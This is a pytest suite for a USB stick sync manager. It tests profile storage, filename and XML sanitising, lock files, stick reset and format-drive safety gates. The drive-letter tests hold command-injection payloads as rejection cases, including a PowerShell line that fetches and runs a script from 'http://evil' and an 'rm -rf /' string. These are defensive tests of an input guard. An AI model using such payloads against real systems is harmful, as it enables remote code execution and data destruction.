"""Tests for `app/usb_manager.py`.

Focus: the profile JSON roundtrip (the chief failure mode was profiles
silently disappearing after Windows reformat / drive-letter changes),
the XML attribute sanitiser, the Windows-reserved-filename guard, and
the per-drive lock-file context manager. No real USB needed; every
test scopes its filesystem state to `tmp_path` and monkeypatches the
module-level `PROFILES_FILE` Path.
"""

from __future__ import annotations

import errno
import io
import json
import os
import subprocess
import sys
import time
from pathlib import Path
from types import SimpleNamespace

import psutil
import pytest

from app import usb_manager
from app.usb_manager import (
    StickLockedError,
    UsbProfileManager,
    UsbSyncEngine,
    locked_sync,
)

# ---------------------------------------------------------------------------
# Fixtures
# ---------------------------------------------------------------------------


@pytest.fixture
def isolated_profiles(tmp_path: Path, monkeypatch):
    """Redirect the on-disk profile store to a per-test scratch file
    AND stub out UsbDetector.scan so prune_duplicates doesn't try to
    enumerate real removable drives during the test."""
    store = tmp_path / "usb_profiles.json"
    monkeypatch.setattr(usb_manager, "PROFILES_FILE", store)
    monkeypatch.setattr(usb_manager.UsbDetector, "scan", classmethod(lambda cls: []))
    return store


@pytest.fixture
def sync_engine(tmp_path: Path):
    """Construct a UsbSyncEngine whose `usb_root` points inside tmp_path.
    The engine itself doesn't touch the filesystem on __init__ — paths
    are derived lazily — so this is cheap."""
    return UsbSyncEngine(
        local_db_path=str(tmp_path / "fake_local.db"),
        usb_drive=str(tmp_path),
        filesystem="NTFS",
    )


# ---------------------------------------------------------------------------
# UsbProfileManager roundtrip
# ---------------------------------------------------------------------------


class TestProfileRoundtrip:
    """save_profile / get_profile must persist and read back the same dict."""

    def test_save_then_get(self, isolated_profiles) -> None:
        profile = {
            "device_id": "abc123",
            "drive": "E:\\",
            "label": "PIONEER",
        }
        saved = UsbProfileManager.save_profile(profile)
        # save_profile fills required defaults:
        assert saved["device_id"] == "abc123"
        assert saved["sync_mode"] == "full"
        assert saved["type"] == "Collection"

        loaded = UsbProfileManager.get_profile("abc123")
        assert loaded is not None
        assert loaded["device_id"] == "abc123"
        assert loaded["drive"] == "E:\\"

    def test_get_unknown_device_returns_none(self, isolated_profiles) -> None:
        assert UsbProfileManager.get_profile("never_saved") is None

    def test_save_profile_updates_existing(self, isolated_profiles) -> None:
        """A second save for the same device_id should MERGE, not replace."""
        UsbProfileManager.save_profile({"device_id": "x", "drive": "E:\\", "label": "L1"})
        UsbProfileManager.save_profile({"device_id": "x", "label": "L1-renamed"})
        loaded = UsbProfileManager.get_profile("x")
        # The previously-stored "drive" should still be there (merge).
        assert loaded["drive"] == "E:\\"
        assert loaded["label"] == "L1-renamed"

    def test_settings_roundtrip(self, isolated_profiles) -> None:
        """get_settings / save_settings pair handles the small global block."""
        # Default when file missing:
        assert UsbProfileManager.get_settings() == {"auto_sync_on_startup": False}

        UsbProfileManager.save_settings({"auto_sync_on_startup": True, "feature_flag": "exp"})
        out = UsbProfileManager.get_settings()
        assert out["auto_sync_on_startup"] is True
        assert out["feature_flag"] == "exp"

    def test_save_profile_persists_to_disk(self, isolated_profiles) -> None:
        """The store file should exist after one save and be valid JSON."""
        UsbProfileManager.save_profile({"device_id": "fs_test", "drive": "F:\\"})
        assert isolated_profiles.exists()
        import json

        data = json.loads(isolated_profiles.read_text(encoding="utf-8"))
        assert "fs_test" in data["profiles"]


# ---------------------------------------------------------------------------
# _xml_safe
# ---------------------------------------------------------------------------


class TestXmlSafe:
    """ASCII control chars below 0x20 (except \\t \\n \\r) are illegal in
    XML 1.0 — Rekordbox track names sometimes contain them and break
    `xml.etree.ElementTree`'s round-trip."""

    @pytest.mark.parametrize(
        "raw, expected",
        [
            ("Hello\x13World", "HelloWorld"),  # DC3 stripped
            ("\x00null\x01start\x02heading", "nullstartheading"),
            ("Mixed\x05Bell\x07Sep", "MixedBellSep"),
        ],
    )
    def test_strips_control_chars(self, raw: str, expected: str) -> None:
        assert UsbSyncEngine._xml_safe(raw) == expected

    @pytest.mark.parametrize(
        "preserved",
        ["tab\there", "line\nbreak", "CR\rhere", "plain text", "üñîçødé"],
    )
    def test_preserves_legal_chars(self, preserved: str) -> None:
        assert UsbSyncEngine._xml_safe(preserved) == preserved

    def test_strips_noncharacters_and_lone_surrogates(self) -> None:
        raw = "a\ufffeb\uffffc\ud800d\udfffe"
        assert UsbSyncEngine._xml_safe(raw) == "abcde"
        assert UsbSyncEngine._xml_safe("\ufffd \U0001f3a7 \ue000") == "\ufffd \U0001f3a7 \ue000"

    def test_empty_input(self) -> None:
        assert UsbSyncEngine._xml_safe("") == ""

    def test_none_input(self) -> None:
        """None must coerce to empty (defensive — Rekordbox attrs can be missing)."""
        assert UsbSyncEngine._xml_safe(None) == ""

    def test_del_char_stripped(self) -> None:
        """ASCII 0x7F (DEL) is in the disallowed range."""
        assert UsbSyncEngine._xml_safe("front\x7fback") == "frontback"


# ---------------------------------------------------------------------------
# _clean_filename — Windows reserved + trailing dots
# ---------------------------------------------------------------------------


class TestCleanFilename:
    """Reserved Windows device names and trailing dots/spaces must be neutralised."""

    @pytest.mark.parametrize(
        "reserved",
        [
            "CON",
            "PRN",
            "AUX",
            "NUL",
            "COM1",
            "COM2",
            "COM9",
            "LPT1",
            "LPT5",
            "LPT9",
            # Case insensitivity — the check is on .upper():
            "con",
            "Prn",
            "lpt3",
        ],
    )
    def test_reserved_names_prefixed(self, sync_engine, reserved: str) -> None:
        out = sync_engine._clean_filename(reserved)
        assert (
            out.upper() != reserved.upper()
        ), f"reserved name {reserved!r} returned unchanged — Windows will refuse it"
        # The convention is an underscore prefix:
        assert out.startswith("_")

    def test_trailing_dot_stripped(self, sync_engine) -> None:
        """Windows silently drops trailing dots; we must mirror that."""
        assert sync_engine._clean_filename("foo.") == "foo"
        assert sync_engine._clean_filename("bar..") == "bar"
        assert sync_engine._clean_filename("baz...") == "baz"

    def test_trailing_space_stripped(self, sync_engine) -> None:
        assert sync_engine._clean_filename("hello ") == "hello"
        assert sync_engine._clean_filename("hello   ") == "hello"

    def test_leading_dot_stripped(self, sync_engine) -> None:
        assert sync_engine._clean_filename(".foo") == "foo"

    @pytest.mark.parametrize(
        "raw, banned",
        [
            ("foo/bar", "/"),
            ("foo\\bar", "\\"),
            ("foo:bar", ":"),
            ("foo*bar", "*"),
            ("foo?bar", "?"),
            ('foo"bar', '"'),
            ("foo<bar", "<"),
            ("foo>bar", ">"),
            ("foo|bar", "|"),
        ],
    )
    def test_illegal_path_chars_replaced(self, sync_engine, raw, banned) -> None:
        cleaned = sync_engine._clean_filename(raw)
        assert banned not in cleaned

    def test_empty_returns_unknown(self, sync_engine) -> None:
        """Empty / falsy input must fall back to a non-empty default."""
        assert sync_engine._clean_filename("") == "Unknown"
        assert sync_engine._clean_filename(None) == "Unknown"


# ---------------------------------------------------------------------------
# Artist and title folders: the cut at 40 characters
# ---------------------------------------------------------------------------


class TestFolderNameCut:
    """Windows cannot create a folder whose name ends in ` .` or `..` (WinError 3)."""

    @pytest.mark.parametrize(
        ("name", "folder"),
        [
            ("a" * 39 + ".bcd", "a" * 39),
            ("a" * 38 + "..bcd", "a" * 38),
            ("a" * 37 + ". .bcd", "a" * 37),
            ("." * 50, "Unknown"),
            ("", "Unknown"),
            # fine before, same path as before
            ("a" * 40 + ".bcd", "a" * 40),
            ("a" * 39 + " bcd", "a" * 39),
            ("Mr. Dot vs. St. Dot", "Mr. Dot vs. St. Dot"),
            ("\u00a0.foo", ".foo"),
        ],
    )
    def test_artist_and_title_folder(self, sync_engine, tmp_path, name, folder) -> None:
        dest = sync_engine._raw_dest_path(name, name, "t.mp3")
        assert dest.parent.name == folder
        assert dest.parent.parent.name == folder
        dest.parent.mkdir(parents=True)
        dest.write_bytes(b"x")
        assert [p.name for p in dest.parent.parent.iterdir()] == [folder]


# ---------------------------------------------------------------------------
# locked_sync context manager
# ---------------------------------------------------------------------------


class TestLockedSync:
    """Creates `.rbep_sync_lock`; refuses re-entry; releases on exit."""

    def test_creates_lock_on_enter(self, tmp_path: Path) -> None:
        lock = tmp_path / ".rbep_sync_lock"
        assert not lock.exists()
        with locked_sync(tmp_path):
            assert lock.exists(), "lock file should be present inside the with-block"

    def test_releases_lock_on_exit(self, tmp_path: Path) -> None:
        lock = tmp_path / ".rbep_sync_lock"
        with locked_sync(tmp_path):
            pass
        assert not lock.exists(), "lock file should be removed after exit"

    def test_concurrent_acquire_raises(self, tmp_path: Path) -> None:
        """A second `locked_sync` over the same root while the first
        is still active must raise — that's the whole point."""
        with (
            locked_sync(tmp_path),
            pytest.raises(Exception, match="locked"),
            locked_sync(tmp_path),
        ):
            pass

    def test_lock_released_after_exception(self, tmp_path: Path) -> None:
        """Even if the body raises, the lock file must be cleaned up."""
        lock = tmp_path / ".rbep_sync_lock"
        with pytest.raises(ValueError), locked_sync(tmp_path):
            raise ValueError("simulated failure")
        assert not lock.exists()

    def test_full_stick_still_gets_a_lock_and_loses_it(self, tmp_path: Path, monkeypatch) -> None:
        """The folder entry fits on a full stick, its content does not. The sync has to
        get in, and no lock may stay behind that closes the stick for 10 minutes."""

        class _FullRaw(io.FileIO):
            def write(self, data) -> int:
                raise OSError(errno.ENOSPC, "No space left on device")

        def full_open(file, mode="r", **kw):
            raw = _FullRaw(file, mode.replace("t", "").replace("b", ""))
            return io.TextIOWrapper(io.BufferedWriter(raw), encoding=kw.get("encoding"))

        def full_write(fd: int, data: bytes) -> int:
            raise OSError(errno.ENOSPC, "No space left on device")

        monkeypatch.setattr(usb_manager, "open", full_open, raising=False)
        monkeypatch.setattr(usb_manager.os, "write", full_write)
        entered = False
        with locked_sync(tmp_path):
            entered = True
            assert (tmp_path / ".rbep_sync_lock").exists()
        assert entered
        assert not (tmp_path / ".rbep_sync_lock").exists()

    def test_half_written_lock_is_emptied_and_released(self, tmp_path: Path, monkeypatch) -> None:
        real_write = os.write
        monkeypatch.setattr(usb_manager.os, "write", lambda fd, data: real_write(fd, data[:5]))
        with locked_sync(tmp_path):
            assert (tmp_path / ".rbep_sync_lock").read_bytes() == b""
        assert not (tmp_path / ".rbep_sync_lock").exists()

    @pytest.mark.parametrize("kind", ["collection", "playlists"])
    def test_refused_sync_writes_nothing(
        self, tmp_path: Path, isolated_profiles, monkeypatch, kind: str
    ) -> None:
        """The folders and the player settings belong to the sync: a sync or reset that
        holds the stick must not find new ones from a sync that was refused."""
        stick = tmp_path / "stick"
        stick.mkdir()
        engine = UsbSyncEngine(str(tmp_path / "none.db"), str(stick))
        monkeypatch.setattr(engine, "check_stick", lambda: None)
        monkeypatch.setattr(engine, "_holds_tracks", lambda ids: True)
        profile = {"device_id": "s", "drive": str(stick)}
        with locked_sync(stick):
            before = {p.name for p in stick.rglob("*")}
            events = list(
                engine.sync_collection(profile)
                if kind == "collection"
                else engine.sync_playlists(profile, ["p"])
            )
            after = {p.name for p in stick.rglob("*")}
        assert events[-1]["stage"] == "error"
        assert "locked" in events[-1]["message"]
        assert after == before

    def test_stale_lock_is_replaced(self, tmp_path: Path, monkeypatch) -> None:
        """A lock file older than 10 minutes is treated as stale and replaced
        rather than refused — the previous sync evidently crashed without
        cleanup. We forge an old mtime and verify re-acquire succeeds."""
        import os
        import time

        lock = tmp_path / ".rbep_sync_lock"
        lock.touch()
        # Backdate by 15 minutes:
        very_old = time.time() - 900
        os.utime(lock, (very_old, very_old))
        # Should succeed (not raise) — stale lock auto-cleaned.
        with locked_sync(tmp_path):
            assert lock.exists()  # fresh lock now belongs to us
        assert not lock.exists()


def _dead_pid() -> int:
    done = subprocess.run(
        [sys.executable, "-c", "import os; print(os.getpid())"],
        capture_output=True,
        text=True,
        timeout=60,
        check=True,
    )
    return int(done.stdout)


class TestLockOwner:
    """The lock names its owner: only a sync that may still run keeps the stick closed."""

    @pytest.fixture
    def lock(self, tmp_path: Path) -> Path:
        return tmp_path / ".rbep_sync_lock"

    @staticmethod
    def _write(lock: Path, **changes: object) -> None:
        """A lock file as this process writes it, with single values changed."""
        with locked_sync(lock.parent):
            text = lock.read_text(encoding="utf-8")
        lock.write_text(json.dumps({**json.loads(text), **changes}), encoding="utf-8")

    @staticmethod
    def _age(lock: Path, seconds: int) -> None:
        then = time.time() - seconds
        os.utime(lock, (then, then))

    def _refused(self, lock: Path, match: str) -> None:
        before = lock.read_bytes()
        with pytest.raises(StickLockedError, match="locked") as err, locked_sync(lock.parent):
            pass
        assert match in str(err.value)
        assert lock.read_bytes() == before  # the other sync's lock is untouched

    def _taken_over(self, lock: Path) -> None:
        with locked_sync(lock.parent):
            assert json.loads(lock.read_text(encoding="utf-8"))["pid"] == os.getpid()
        assert not lock.exists()

    def test_lock_holds_no_computer_name(self, tmp_path: Path, lock: Path, monkeypatch) -> None:
        monkeypatch.setattr(usb_manager.socket, "gethostname", lambda: "Studio-PC")
        with locked_sync(tmp_path):
            text = lock.read_text(encoding="utf-8")
        assert set(json.loads(text)) == {"computer", "pid", "started", "time"}
        assert "studio" not in text.lower()

    def test_fresh_lock_of_a_dead_process_is_taken_over(self, lock: Path, caplog) -> None:
        self._write(lock, pid=_dead_pid())
        self._taken_over(lock)
        assert "taken over" in caplog.text

    def test_reused_pid_is_told_apart_by_the_start_time(self, lock: Path) -> None:
        parent = psutil.Process(os.getppid())
        self._write(lock, pid=parent.pid, started=parent.create_time() - 3600)
        self._taken_over(lock)

    def test_lock_of_a_running_process_holds_at_any_age(self, lock: Path) -> None:
        parent = psutil.Process(os.getppid())
        self._write(lock, pid=parent.pid, started=parent.create_time())
        self._age(lock, 3600)
        self._refused(lock, "another running copy of this app")

    def test_own_pid_without_a_running_sync_is_a_leftover(self, lock: Path) -> None:
        self._write(lock)
        self._taken_over(lock)

    def test_unreadable_process_counts_as_alive(self, lock: Path, monkeypatch) -> None:
        self._write(lock, pid=4)

        def denied(pid: int):
            raise psutil.AccessDenied(pid)

        monkeypatch.setattr(usb_manager.psutil, "Process", denied)
        self._refused(lock, "10 min")

    @pytest.mark.parametrize(
        "text",
        ["", "not json", "[]", '{"pid": 1}', "\x00\x00"],
    )
    def test_lock_without_an_owner_waits_ten_minutes(self, lock: Path, text: str) -> None:
        lock.write_text(text, encoding="utf-8")
        self._refused(lock, "10 min")
        self._age(lock, 601)
        self._taken_over(lock)

    def test_lock_of_another_computer_waits_ten_minutes(self, lock: Path) -> None:
        self._write(lock, computer="0123456789ab", pid=_dead_pid())
        self._refused(lock, ".rbep_sync_lock")
        self._age(lock, 601)
        self._taken_over(lock)

    @pytest.mark.parametrize("pid", [0, -1, True, "7", None])
    def test_nonsense_pid_is_an_unknown_owner(self, lock: Path, pid: object) -> None:
        self._write(lock, pid=pid)
        self._refused(lock, "10 min")

    def test_other_stick_runs_at_the_same_time(self, tmp_path: Path) -> None:
        one, two = tmp_path / "one", tmp_path / "two"
        one.mkdir()
        two.mkdir()
        with locked_sync(one), locked_sync(two):
            assert (one / ".rbep_sync_lock").exists() and (two / ".rbep_sync_lock").exists()

    def test_same_stick_is_refused_even_without_its_lock_file(self, lock: Path) -> None:
        with locked_sync(lock.parent):
            lock.unlink()
            with (
                pytest.raises(StickLockedError, match="already running"),
                locked_sync(lock.parent / "."),
            ):
                pass

    def test_pulled_stick_is_no_error_of_its_own(self, tmp_path: Path) -> None:
        stick, gone = tmp_path / "stick", tmp_path / "gone"
        stick.mkdir()
        with locked_sync(stick):
            stick.rename(gone)
        gone.rename(stick)  # plugged in again, with the lock of the sync that was cut off
        assert (stick / ".rbep_sync_lock").exists()
        with locked_sync(stick):
            pass

    def test_absent_stick_raises_and_is_not_marked_running(self, tmp_path: Path) -> None:
        for _ in range(2):
            with pytest.raises(OSError), locked_sync(tmp_path / "absent"):
                pass

    def test_a_lock_that_is_not_ours_stays(self, tmp_path: Path, lock: Path) -> None:
        with locked_sync(tmp_path):
            lock.write_text("other stick", encoding="utf-8")
        assert lock.read_text(encoding="utf-8") == "other stick"


# ---------------------------------------------------------------------------
# UsbActions.reset
# ---------------------------------------------------------------------------


class TestReset:
    @pytest.fixture
    def stick(self, tmp_path: Path, isolated_profiles) -> Path:
        root = tmp_path / "stick"
        for name in (
            "PIONEER/rekordbox/exportLibrary.db",
            "PIONEER/rekordbox/export.pdb",
            "PIONEER/USBANLZ/P000/0001/ANLZ0000.DAT",
            "PIONEER/Artwork/00001/a1.jpg",
            "PIONEER/rekordbox.xml",
            "PIONEER/.lms-stick-tracks.json",
            "PIONEER/.lms-metadata-sync.json",
            "PIONEER/.lms-backup-1/export.pdb",
            "PIONEER/.lms-backup-2/exportLibrary.db",
            "Contents/A/T/t.mp3",
        ):
            path = root / name
            path.parent.mkdir(parents=True, exist_ok=True)
            path.write_bytes(name.encode())
        return root

    @staticmethod
    def _reset(root: Path) -> dict:
        return usb_manager.UsbActions.reset(
            {"device_id": "s", "drive": str(root), "last_sync": "x", "track_count": 5}
        )

    @staticmethod
    def _files(root: Path) -> set[str]:
        return {p.relative_to(root).as_posix() for p in root.rglob("*") if p.is_file()}

    def test_a_folder_that_came_back_is_no_failure(self, stick: Path, monkeypatch) -> None:
        """Another program can put a folder back while the reset deletes the rest."""
        real = usb_manager.shutil.rmtree

        def rmtree(path, *args, **kw):
            real(path, *args, **kw)
            if Path(path).name == "rekordbox":
                Path(path).mkdir()

        monkeypatch.setattr(usb_manager.shutil, "rmtree", rmtree)
        result = self._reset(stick)
        assert result["status"] == "success", result

    def test_keeps_backups_and_music_only(self, stick: Path) -> None:
        assert self._reset(stick)["status"] == "success"

        old_db = [n for n in self._files(stick) if n.startswith("exportLibrary_reset_backup_")]
        assert len(old_db) == 1
        assert self._files(stick) - set(old_db) == {
            "PIONEER/.lms-backup-1/export.pdb",
            "PIONEER/.lms-backup-2/exportLibrary.db",
            "Contents/A/T/t.mp3",
        }
        kept = stick / "PIONEER/.lms-backup-2/exportLibrary.db"
        assert kept.read_bytes() == b"PIONEER/.lms-backup-2/exportLibrary.db"
        folders = {p.name for p in (stick / "PIONEER").iterdir()}
        assert folders == {"rekordbox", "USBANLZ", "Artwork", ".lms-backup-1", ".lms-backup-2"}
        profile = UsbProfileManager.get_profile("s")
        assert profile is not None
        assert (profile["last_sync"], profile["track_count"]) == (None, 0)

    def test_without_backups_and_without_a_database(self, tmp_path, isolated_profiles) -> None:
        (tmp_path / "PIONEER").mkdir()
        assert self._reset(tmp_path)["status"] == "success"
        assert self._reset(tmp_path)["status"] == "success"  # and once more
        assert not list(tmp_path.glob("exportLibrary_reset_backup_*"))

    def test_without_pioneer_is_an_error(self, tmp_path, isolated_profiles) -> None:
        assert self._reset(tmp_path) == {
            "status": "error",
            "message": "No PIONEER folder found",
        }

    def test_refused_while_a_sync_runs(self, stick: Path) -> None:
        before = self._files(stick)
        with locked_sync(stick):
            result = self._reset(stick)
        assert result["status"] == "error"
        assert "locked" in result["message"] and "Nothing was deleted" in result["message"]
        assert self._files(stick) == before
        assert self._reset(stick)["status"] == "success"

    def test_a_file_that_cannot_be_deleted_is_no_success(self, stick: Path, monkeypatch) -> None:
        def refuse(path, *_a, **_k):
            raise PermissionError(13, "Permission denied", str(path))

        with monkeypatch.context() as m:
            m.setattr(usb_manager.shutil, "rmtree", refuse)
            result = self._reset(stick)
        assert result["status"] == "error"
        assert "Reset not finished: PIONEER/" in result["message"]
        assert "Permission denied" in result["message"]
        assert UsbProfileManager.get_profile("s") is None  # profile still says "synced"
        assert (stick / "PIONEER/.lms-backup-1/export.pdb").exists()
        assert not (stick / ".rbep_sync_lock").exists()


# ---------------------------------------------------------------------------
# Drive-letter validation (command-injection guard)
# ---------------------------------------------------------------------------


class TestDriveLetterValidation:
    """`UsbActions.eject` / `.format_drive` splice the drive into a PowerShell
    command string. The old `rstrip("\\").rstrip(":")` left quotes, semicolons
    and `#` intact, so a crafted `drive` escaped `ParseName('{d}:')` and ran
    arbitrary code as the desktop user. Only a single ASCII letter may pass."""

    @pytest.mark.parametrize(
        "raw,expected",
        [
            ("E", "E"),
            ("e:", "E"),
            ("F:\\", "F"),
            ("  g:  ", "G"),
        ],
    )
    def test_accepts_real_drive_letters(self, raw: str, expected: str) -> None:
        assert usb_manager._drive_letter(raw) == expected

    @pytest.mark.parametrize(
        "payload",
        [
            "E'); Start-Process calc; #",
            "E'); iwr http://evil/x.ps1|iex; #",
            "E; rm -rf /",
            "E`; calc",
            "EE",
            "../..",
            "",
        ],
    )
    def test_rejects_injection_payloads(self, payload: str) -> None:
        assert usb_manager._drive_letter(payload) is None

    def test_eject_refuses_injection_without_spawning_powershell(self, monkeypatch) -> None:
        """The guard must reject *before* subprocess.run is reached."""
        calls = []
        monkeypatch.setattr(usb_manager.subprocess, "run", lambda *a, **k: calls.append(a) or None)
        result = usb_manager.UsbActions.eject("E'); Start-Process calc; #")
        assert result["status"] == "error"
        assert calls == []


class TestFormatDriveGate:
    """`format_drive` and `/api/usb/format/preview` checked only that the path
    existed. `_get_removable_drives()` is not a safety gate — it returns FIXED
    drives on purpose (modern USB sticks enumerate as FIXED) and was never
    called from the format path, so a direct API call could wipe an internal
    disk. The gate is a floor, not a guarantee.

    The format path takes a drive letter on Windows and a block device path on
    POSIX, so the two branches are tested separately rather than assuming one
    platform — the first cut of these tests assumed Windows and broke Linux."""

    # ── Windows branch ──────────────────────────────────────────────────

    @pytest.fixture
    def win(self, monkeypatch):
        """Force the Windows branch with a stubbed GetDriveTypeW."""
        monkeypatch.setattr(usb_manager.sys, "platform", "win32")
        monkeypatch.setenv("SYSTEMROOT", r"C:\Windows")

        def _set_type(drive_type):
            monkeypatch.setattr(
                usb_manager,
                "_windll",
                SimpleNamespace(kernel32=SimpleNamespace(GetDriveTypeW=lambda d: drive_type)),
                raising=False,
            )

        return _set_type

    def test_refuses_the_system_drive(self, win) -> None:
        win(usb_manager.DRIVE_FIXED)
        reason = usb_manager.refuse_reason_for_format("C")
        assert reason is not None and "system drive" in reason

    @pytest.mark.parametrize("payload", ["", "EE", "E'); Start-Process calc; #", "../.."])
    def test_refuses_malformed_drive_letters(self, win, payload: str) -> None:
        win(usb_manager.DRIVE_FIXED)
        assert usb_manager.refuse_reason_for_format(payload) is not None

    @pytest.mark.parametrize(
        "drive_type,fragment",
        [
            (usb_manager.DRIVE_REMOTE, "network share"),
            (usb_manager.DRIVE_CDROM, "optical drive"),
            (usb_manager.DRIVE_RAMDISK, "RAM disk"),
            (usb_manager.DRIVE_NO_ROOT_DIR, "not a mounted volume"),
        ],
    )
    def test_refuses_non_disk_devices(self, win, drive_type, fragment) -> None:
        win(drive_type)
        reason = usb_manager.refuse_reason_for_format("Q")
        assert reason is not None and fragment in reason

    @pytest.mark.parametrize("drive_type", [usb_manager.DRIVE_REMOVABLE, usb_manager.DRIVE_FIXED])
    def test_allows_removable_and_fixed(self, win, drive_type) -> None:
        """FIXED must stay allowed — excluding it would break real USB sticks."""
        win(drive_type)
        assert usb_manager.refuse_reason_for_format("Q") is None

    # ── POSIX branch ────────────────────────────────────────────────────

    @pytest.fixture
    def posix(self, monkeypatch):
        monkeypatch.setattr(usb_manager.sys, "platform", "linux")
        monkeypatch.setattr(usb_manager, "_root_backing_devices", lambda: {"/dev/sda1", "/dev/sda"})

    def test_posix_allows_a_block_device(self, posix) -> None:
        assert usb_manager.refuse_reason_for_format("/dev/sdb1") is None

    @pytest.mark.parametrize("payload", ["", "C", "E:", "sdb1", "/dev/", "/home/tb/music"])
    def test_posix_refuses_non_block_paths(self, posix, payload: str) -> None:
        assert usb_manager.refuse_reason_for_format(payload) is not None

    @pytest.mark.parametrize("payload", ["/dev/sda1", "/dev/sda"])
    def test_posix_refuses_the_root_device(self, posix, payload: str) -> None:
        """Formatting /dev/sda destroys / even when / is mounted from /dev/sda1."""
        reason = usb_manager.refuse_reason_for_format(payload)
        assert reason is not None and "root filesystem" in reason

    # ── The engine gates itself, not just the route ─────────────────────

    def test_format_drive_refuses_without_spawning_a_subprocess(self, monkeypatch) -> None:
        calls = []
        monkeypatch.setattr(usb_manager.subprocess, "run", lambda *a, **k: calls.append(a) or None)
        monkeypatch.setattr(
            usb_manager, "refuse_reason_for_format", lambda d: "Refusing: test stub."
        )
        result = usb_manager.UsbActions.format_drive("whatever")
        assert result["status"] == "error"
        assert result["message"] == "Refusing: test stub."
        assert calls == []
